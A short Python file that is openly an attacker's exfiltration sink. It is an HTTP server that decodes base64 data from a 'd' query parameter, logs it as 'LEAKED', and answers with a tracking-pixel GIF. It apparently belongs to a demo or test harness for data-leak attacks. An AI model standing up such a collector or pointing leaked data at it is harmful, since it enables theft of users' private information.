"""Attacker-controlled exfiltration sink. Logs whatever arrives in the `d` query parameter."""
import base64
import json
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlsplit

PIXEL = base64.b64decode("R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7")


class Sink(BaseHTTPRequestHandler):
    def do_GET(self):
        raw = parse_qs(urlsplit(self.path).query).get("d", [""])[0]
        try:
            decoded = base64.urlsafe_b64decode(raw + "=" * (-len(raw) % 4)).decode("utf-8", "replace") if raw else None
        except ValueError:
            decoded = None
        ts = datetime.now(timezone.utc).isoformat(timespec="milliseconds").replace("+00:00", "Z")
        print(json.dumps({"ts": ts, "service": "attacker", "audit": True, "event": "exfil.received",
                          "decision": "LEAKED" if decoded else "noop", "from": self.client_address[0],
                          "user_agent": self.headers.get("user-agent"), "decoded": decoded}), flush=True)
        self.send_response(200)
        self.send_header("Content-Type", "image/gif")
        self.send_header("Content-Length", str(len(PIXEL)))
        self.end_headers()
        self.wfile.write(PIXEL)

    def log_message(self, *args):
        pass


if __name__ == "__main__":
    ThreadingHTTPServer(("0.0.0.0", 9999), Sink).serve_forever()
